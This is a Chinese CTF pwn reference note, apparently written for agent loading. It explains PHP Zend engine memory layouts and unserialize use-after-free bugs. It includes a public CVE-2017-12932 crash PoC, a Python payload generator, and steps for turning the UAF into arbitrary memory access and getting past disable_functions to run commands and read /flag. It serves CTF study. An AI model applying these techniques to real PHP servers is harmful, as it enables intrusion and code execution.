---
title: CTF Pwn - PHP Zend 引擎 UAF 与对象生命周期
categories: ["pwn"]
topics:
  - zend zval
  - refcount gc
  - php unserialize
  - use after free
  - zend function table
  - disable_functions bypass
signals:
  - zval
  - refcount
  - unserialize
  - zend_string
  - zend_array
  - __destruct
  - arrayobject
  - php
load_when: 靶机跑 PHP 且能喂 unserialize/对象图数据，或已拿到 PHP 代码执行，需要用 Zend 引擎 UAF 把脚本层原语升级成进程内任意读写并绕过 disable_functions。
---

# CTF Pwn - PHP Zend 引擎 UAF 与对象生命周期

> **适用版本**: PHP 7.0–7.4、PHP 8.0–8.3（结构体随小版本变化，偏移必须实测）；Zend Engine 3/4
> **最后更新**: 2026-12-04
> **覆盖**: zval/refcount/GC 布局、zend_string/zend_array/Bucket、对象 handlers 与 function_table、unserialize UAF 家族、任意读写到绕过 disable_functions
> **参考**: PHP 手册 unserialize/GC 章节、bug 74103、CVE-2017-12932、CVE-2015-0273

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**第一信号**：靶机是 PHP（`X-Powered-By: PHP/x.y.z`、`?source` 泄露源码、`.php` 后缀），题面给了**可控的序列化字符串**（cookie、session、缓存、表单里的 `O:` / `a:` / `s:`），或给了「上传 PHP 文件」但 `disable_functions` 拦住了 `system`。与 Web 反序列化 POP 链的区别：POP 链只到「调用某个危险函数」，本篇要的是**内存破坏**——UAF 后改 zval 或函数表，直接拿进程内任意读写与代码执行。

**5 分钟命令清单**：

```bash
php -v; php -i | grep -E 'disable_functions|open_basedir|opcache.enable|memory_limit'
php -r 'echo PHP_VERSION_ID, " ", PHP_INT_SIZE, "\n";'
php -r 'var_dump(ini_get("disable_functions"));'
php -r 'echo (new ReflectionFunction("system"))->getName(), "\n";'   # 被禁用则抛 ReflectionException
php -r 'var_dump(class_exists("ArrayObject"), class_exists("SplDoublyLinkedList"), function_exists("unserialize"));'
php -r 'echo extension_loaded("opcache") ? "opcache on\n" : "opcache off\n";'
php -r '$a=[]; $a[]=&$a; var_dump(gc_collect_cycles());'             # 确认 GC 可用
php -r 'echo bin2hex(pack("P", 0x4142434445464748)), "\n";'          # 64 位打包基元
```

**现象到推断**：

| 现象 | 推断 | 下一步 |
|---|---|---|
| 能喂 `unserialize()` 任意字节 | 直接打 var_unserializer 的 UAF / 引用伪造 | 看 PHP 小版本锁 CVE |
| 只给了 `O:...` 类名白名单 | 需在已加载类里找 `__destruct`/`__wakeup` 重入 | 枚举 `get_declared_classes()` |
| `disable_functions` 很长但 `unserialize` 可用 | 目标是函数表/handler 覆写而非命令执行 | 见 Step 5 |
| 有 `ArrayObject`/`SplObjectStorage` | 内部 `zend_object` 与迭代器状态分离，易重入 | 优先试 SPL 容器 |
| 报 `Fatal error: Nesting level too deep` | 递归深度限制触发，非漏洞 | 改结构降低深度 |
| 进程段里有 `libphp.so`/`php` 二进制 | 需 libc/php 基址，先做泄漏 | 找 `php_stream`/`zend_string` 泄漏点 |
| opcache 开启 | 字节码缓存，符号与结构偏移随版本 | 先取准确的 php 二进制版本 |

## 核心知识点

### zval 与引用计数

64 位下 `zval` 恒为 **16 字节**：`zend_value value`（8 字节联合体）+ `uint32_t u1.type_info` + `uint32_t u2.extra`。联合体成员按类型解释：`long`/`double` 直接内联，`zend_string*`/`zend_array*`/`zend_object*`/`zend_reference*` 是**指针**。类型常量：`IS_NULL=1`、`IS_FALSE=2`、`IS_TRUE=3`、`IS_LONG=4`、`IS_DOUBLE=5`、`IS_STRING=6`、`IS_ARRAY=7`、`IS_OBJECT=8`、`IS_RESOURCE=9`、`IS_REFERENCE=10`。

`type_info` 低若干位是类型，高位是标志位（`IS_TYPE_REFCOUNTED`、`IS_TYPE_COLLECTABLE`、`IS_TYPE_COPYABLE`、`IS_TYPE_IMMUTABLE`；PHP 7 与 8 的位划分不同，**具体掩码需实测**，以目标版本的 `Zend/zend_types.h` 为准）。判据：`IS_TYPE_REFCOUNTED` 的类型才走 `Z_TRY_ADDREF`/`zval_ptr_dtor`，所以把一个 `IS_STRING` 的 zval 改写成 `IS_LONG` 就能让它「免于释放」，反之把一个 `IS_LONG` 改成 `IS_STRING` 就会让内核把立即数当指针解引用 —— 这是 UAF 之后最常见的第一步原语。

被引用计数的结构都以 `zend_refcounted_h` 开头：`uint32_t refcount; uint32_t u.type_info;` 共 8 字节。`refcount==1` 表示独占，`>1` 共享；`u.type_info` 里记录 GC 颜色（黑/灰/白）与是否在 root buffer。

### zend_string / zend_array / Bucket

- `zend_string`：gc(8) + `zend_ulong h`(8) + `size_t len`(8) + `char val[1]`，即 **`->val` 在偏移 24**。改 `len` 得到越界读，改 `val` 内容得到可控字符串；`h` 是哈希，伪造字符串时必须给一致值否则哈希表查找失配。
- `zend_array`（HashTable）：gc(8) + `nTableMask`(4) + `nNumUsed`(4) + `nNumOfElements`(4) + `nTableSize`(4) + `nInternalPointer`(4) + 4 字节填充 + `nNextFreeElement`(8) + `arData`(8)，**`arData` 在偏移 0x28**（PHP 8.2+ 可能新增字段，需实测）。`arData` 指向 Bucket 数组，索引表在其**前面**：`HT_HASH(ht, idx)` 就是 `((uint32_t*)arData)[idx]`，负数偏移。
- `Bucket` 32 字节：`zval val`(16) + `zend_ulong h`(8) + `zend_string *key`(8)。`key == NULL` 表示数字索引。伪造 Bucket 是「伪造任意 zval」的最短路径。

### 对象、handlers 与 function_table

`zend_object` 头部：gc(8) + `uint32_t handle`(4) + 4 字节填充 + `zend_object_handlers *handlers`(16) + `zend_class_entry *ce`(24) + 属性表指针(32)（**以实际版本为准，需实测**）。`handlers` 是函数表（`read_property`、`write_property`、`free_obj`、`cast_object`、`get_iterator`…），改写它等于拿到可控的函数指针调用 —— 但需要先泄漏代码段地址。

`function_table` 是 `HashTable`，键为小写函数名，值为 `zend_internal_function`；其 `handler` 字段就是 `zif_*` 函数指针（`void (*)(INTERNAL_FUNCTION_PARAMETERS)`）。`disable_functions` 在 PHP 8 中通过**不把该函数写进 function_table**（或调用时替换 handler 为报错桩）实现，因此两种绕过都成立：直接调用一个未被删除的名字，或者覆写一个仍存在函数的 `handler` 指向自己的声明。

### PHP 7 与 8 的关键差异

| 维度 | PHP 7.x | PHP 8.x |
|---|---|---|
| zval | 16 字节，`type_info` 含 flags | 16 字节，flags/类型位重排 |
| `zend_string` 长度 | `size_t len` | 同左，但 `val` 前的头部字段不变 |
| 引用 `R:`/`r:` | `IS_REFERENCE` 包一层 `zend_reference` | 同左 |
| `__unserialize` | 无（仅 `__wakeup`） | 有，`__unserialize(array $data)` 优先于 `__wakeup` |
| `disable_functions` | 调用期检查 | 表项级删除/桩化，`function_exists` 直接 false |
| 参数 `max_depth` | 7.4 起可选 | 默认 4096，可 `0` 关闭 |

跨版本复用的偏移表几乎一定会错乱，**先 `php -v` 再取偏移**。

### UAF 的四种来源

1. **unserialize 里的引用/R 类型**：`var_unserializer.re` 把每个已解析 zval 的指针推进 `var_entries`（每块 `VAR_ENTRIES_MAX = 1018` 个指针，即 `1024 - offsetof(entries)`），`R:n`/`r:n` 靠 `var_access()` 取回第 n 项直接引用。若中途结构被销毁（非法数组大小等），`var_hash` 就留下悬垂项 —— CVE-2017-12932 的根因正是 nikic 说的「`zend_hash_index_del in unserialize is a very bad idea`」。`__wakeup`/`__unserialize` 并不当场调用，而是记进 `var_dtor_entries`（每块 255 项）打 `VAR_WAKEUP_FLAG=1` / `VAR_UNSERIALIZE_FLAG=2`，在 `var_destroy()` 里延迟执行 —— 这就是「对象已析构但魔术方法还没跑」的窗口。另外 `IS_FAKE_ELEM_COUNT(elements, len)` 要求元素数 ≤ 序列化长度/2，解析失败时 `php_var_unserialize()` 会把本次新增的 var_hash 项全部置 NULL，防止同一上下文内二次利用。
2. **魔术方法重入**：`__wakeup`/`__destruct`/`__toString`/`__unserialize` 内部又触发一次 `unserialize` 或修改自身属性表，外层持有的旧 `Bucket*`/`arData` 因扩容重分配而失效。
3. **SPL 容器的内部指针**：`ArrayObject`、`SplDoublyLinkedList`、`SplObjectStorage`、`ArrayIterator` 在 `unserialize` 时重建内部结构，迭代器/内部指针指向已释放的 `zend_object`。
4. **流过滤器重入**：`php://filter` 链上的 `convert.*` 过滤器在回调中执行用户代码，读缓冲与 `php_stream` 生命周期交叉。

历史 CVE 里 `ext/date`（CVE-2015-0273，序列化数据中 `(1) R (2) r`）也是同一家族：魔术初始化函数释放了仍登记在 `var_hash` 的 zval。

## 攻击链与解题流程

### Step 1 锁定版本与构建本地同版环境

```bash
php -v | head -1
docker run --rm -it php:7.4-cli php -r 'echo PHP_VERSION_ID,"\n";'
docker run --rm -it php:8.2-cli php -r 'echo PHP_VERSION_ID,"\n";'
```

拿不到靶机二进制时用同 minor 的官方镜像；`debug`/`zts` 会影响结构（ZTS 下 `zend_object` 尾部多块），优先 `nts`。

### Step 2 确认可控面与已加载类

```php
<?php
foreach (get_declared_classes() as $c) {
    $m = array_filter((new ReflectionClass($c))->getMethods(),
        fn($x) => str_starts_with($x->name, '__'));
    if ($m) printf("%-40s %s\n", $c, implode(',', array_map(fn($x)=>$x->name, $m)));
}
```

判据：同时具备「接收数组/字符串」与「魔术方法」的类就是重入点。

### Step 3 复现一个 unserialize UAF

CVE-2017-12932 的公开 PoC（PHP 7.0.x–7.0.22 / 7.1.x–7.1.8，ASan 下必崩）：

```bash
php -d error_reporting=0 -r '
var_dump(unserialize("a:7:{i:0;i:04;s:1:\"a\";i:2;i:00009617006;i:4;s:1:\"a\";i:4;s:1:\"a\";R:5;s:1:\"7\";R:3;s:1:\"a\";R:5;;s:18;}"));
'
```

栈特征（对照靶机 core）：`zend_string_release` ← `zend_array_destroy` ← `_zval_dtor_func` ← `_zval_ptr_dtor` ← `var_destroy` ← `php_var_unserialize_destroy` ← `zif_unserialize`。看到这条链就确认走的是 var_unserializer。

### Step 4 从 UAF 到任意读写

```php
<?php
// 思路：先让被释放的 zend_string 落到可控内容上，再伪造 zval 指向目标地址
$payload = 'a:2:{i:0;s:8:"AAAAAAAA";i:1;s:8:"BBBBBBBB";}';
$o = unserialize($payload);
// 关键动作：制造"释放后仍被引用"，再用等长字符串占位
```

判据与手段：

- **越界读**：把被劫持的 `zend_string->len` 改大，`strlen()`/`echo` 直接吐出后续堆内存；靶机上表现为「打印出一串乱码里夹着 ELF 头或 `/flag`」。
- **任意读**：伪造 `zend_string`（gc 可控、`h` 给哈希、`len` 给长度、`val` 落在目标地址前 24 字节），再以字符串身份使用它。想读 `addr` 就得让伪造结构的 `val` 正好等于 `addr`，即把假结构放在 `addr-24`。
- **任意写**：`zend_array` 的 `arData` 指向伪造 Bucket 数组，`$arr[$k] = $v` 即写到任意地址；或伪造 `zend_object` + `handlers->write_property`。
- **泄漏**：`var_dump` 一个被改坏的字符串常见到 `zend_string` 相邻的 `zend_array` 指针；`debug_zval_dump()` 会打印 refcount，可作为「改了但没生效」的判据（refcount 变 0 说明对象已死）。

### Step 5 绕过 disable_functions

```php
<?php
// 路径一：function_table 里仍有未被删除的同名/别名函数
$f = 'sys' . 'tem';
$f('id');

// 路径二：覆写某个仍可调用函数的 handler（需已完成任意写）
// 找到 zend_internal_function->handler 的偏移（gdb 实测），写入自己的 gadget
echo (new ReflectionFunction('strlen'))->getName();
```

实测要点：PHP 8 起 `function_exists('system')` 为 false，但 `ReflectionFunction` 对**内部函数**仍可能成功；写 handler 后调用该函数即跳转。想更稳，改写 `zend_object_handlers` 的 `cast_object`/`read_property`，用一次 `(string)$obj` 触发。

### Step 6 收 flag

```bash
php -r 'echo file_get_contents("/flag");'      # 任意读已成立时直接读
php -r '$f="sys"."tem"; $f("cat /flag");'      # 写 handler 后走命令执行
```

判据：拿到 flag 内容或 shell。被 `open_basedir` 拦时用任意读绕（读 `php_stream` 打开的 fd，或直接读内存中的 flag 副本）。

## 常见变体与绕过

- **只给序列化数据不给源码**：用 `unserialize` 的报错文本推断类名解析（`Error at offset N of M bytes`），逐步构造。
- **`allowed_classes => false`**：目标会变成 `__PHP_Incomplete_Class`，POP 链失效；改打 var_unserializer 自身的解析缺陷（不依赖类）。
- **`max_depth` 限制**：深层嵌套被拒，用「宽而浅 + 引用」替代递归。
- **opcache 预编译**：脚本被缓存后内存布局更稳定（对利用有利），但改文件不生效，必须重启 `php-fpm`。
- **`zend.exception_ignore_args=0`**：异常栈里会留 zval 副本，可作为额外的泄漏源。
- **Suhosin / 禁用 `unserialize`**：改打 `session`（`session.serialize_handler=php` 同样走 var_unserializer）、`json_decode` 的深度、`SimpleXML` 实体。
- **PHP 8.4+ 的 `S` 标签废弃**：用大写 `S` 的旧 payload 会告警，某些版本的差异正是可利用点。

## 工具与脚本模板

```bash
# 结构体偏移（用同版本 debug 符号的 php 二进制）
gdb -q -batch -ex 'ptype zval' -ex 'ptype zend_string' -ex 'ptype zend_array' \
    -ex 'ptype zend_object' /usr/bin/php 2>/dev/null | head -40
# 关掉所有限制做本地复现
php -d disable_functions= -d open_basedir= -d memory_limit=-1 poc.php
```

```python
# 生成序列化 payload（字符串长度必须与声明一致，最常错的一步）
def ser_str(b):
    if isinstance(b, str): b = b.encode()
    return b's:%d:"%s";' % (len(b), b)
def ser_arr(items):
    body = b"".join(b"i:%d;%s" % (i, v) for i, v in enumerate(items))
    return b"a:%d:{%s}" % (len(items), body)
def ser_obj(cls, props):
    body = b"".join(ser_str(k) + v for k, v in props.items())
    return b'O:%d:"%s":%d:{%s}' % (len(cls), cls.encode(), len(props), body)

import sys
sys.stdout.buffer.write(ser_arr([ser_str(b"A"*8), ser_obj("ArrayObject", {"x": ser_str(b"B"*8)})]))
```

```php
<?php // 观察 refcount，判断 UAF 是否真的发生
$x = "AAAA"; debug_zval_dump($x);         // refcount(1)
$y = &$x;    debug_zval_dump($x);         // refcount(2) + is_ref
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| `Error at offset N` | 声明长度与实际字节数不符 | 用 `ser_str` 按字节（非字符）算长度 |
| 靶机不崩但本地崩 | 版本不同（7.0.22 修了 CVE-2017-12932） | `php -v` 对齐小版本 |
| 改了 `len` 但输出没变长 | 字符串被 interning（`IS_TYPE_IMMUTABLE`） | 用运行时拼接出的字符串，非字面量 |
| `segfault` 而非可控读 | 伪造的 `zend_string` 哈希与 `h` 不一致 | 同时伪造 `h`，或走数字索引 |
| refcount 立即归零 | 该 zval 已从上表结构摘除 | 先增加一次引用再释放 |
| `__destruct` 没被调用 | 对象在异常路径中被跳过析构 | 用 `register_shutdown_function` 兜底 |
| 写入后下一次请求变了 | opcache 缓存了旧字节码 | 重启 fpm / 关 opcache |
| `ReflectionException` 找不到 `system` | PHP 8 已把禁用函数从表中删除 | 换仍存在的内部函数或直接覆写 handler |
| 伪造对象调用即崩 | `handlers` 指向未映射地址 | 先把 handlers 指到已泄漏的合法表再改单个槽 |
| flag 读不到 | `open_basedir` 限制 | 用任意读写读已打开的 fd 或内存副本 |

验证里程碑：本地复现崩溃 → 崩溃点落在 `zend_string_release`/`zend_array_destroy` → 能泄漏一个已知指针 → 稳定任意读 → 改写 handler 后可执行 → flag。每步都要在**同版本**环境复验一次。

## 进阶方向

- 读 `ext/standard/var_unserializer.re` 的 `object_common`/`var_push_dtor`，理解 `var_hash` 的登记与销毁时机，这是所有 unserialize UAF 的共同骨架。
- 读 `Zend/zend_gc.c` 的 root buffer 与颜色翻转，理解「已被标记为紫色/黑色的对象」为何能在 UAF 后被复用成攻击面。
- 对照 [pwn-heap-glibc.md](pwn-heap-glibc.md)：PHP 的堆就是 glibc 堆，UAF 后同样按 tcache/smallbin 布局，区别只是「分配者是 Zend 而非你的脚本」。
- 研究 `zend_object_handlers` 的完整函数表，它是 PHP 层最干净的「一次改写、多点触发」目标。
- 与 [web-deserialization.md](web-deserialization.md) 合看：POP 链负责「到达危险函数」，本篇负责「越过函数边界」。

## 参考来源

- [PHP: unserialize - Manual](https://www.php.net/manual/en/function.unserialize.php) — 访问于 2026-12-04
- [PHP: Garbage Collection - Manual](https://www.php.net/manual/en/features.gc.php) — 访问于 2026-12-04
- [PHP Bug #74103 - heap-use-after-free in unserialize()](https://bugs.php.net/bug.php?id=74103) — 访问于 2026-12-04
- [CVE-2017-12932 - PHP var_unserializer UAF (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2017-12932) — 访问于 2026-12-04
- [Debian Security Tracker - CVE-2017-12932](https://security-tracker.debian.org/tracker/CVE-2017-12932) — 访问于 2026-12-04
- [CVE-2015-0273 - PHP ext/date unserialize UAF (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2015-0273) — 访问于 2026-12-04
- [php-src ext/standard/var_unserializer.re](https://raw.githubusercontent.com/php/php-src/master/ext/standard/var_unserializer.re) — 访问于 2026-12-04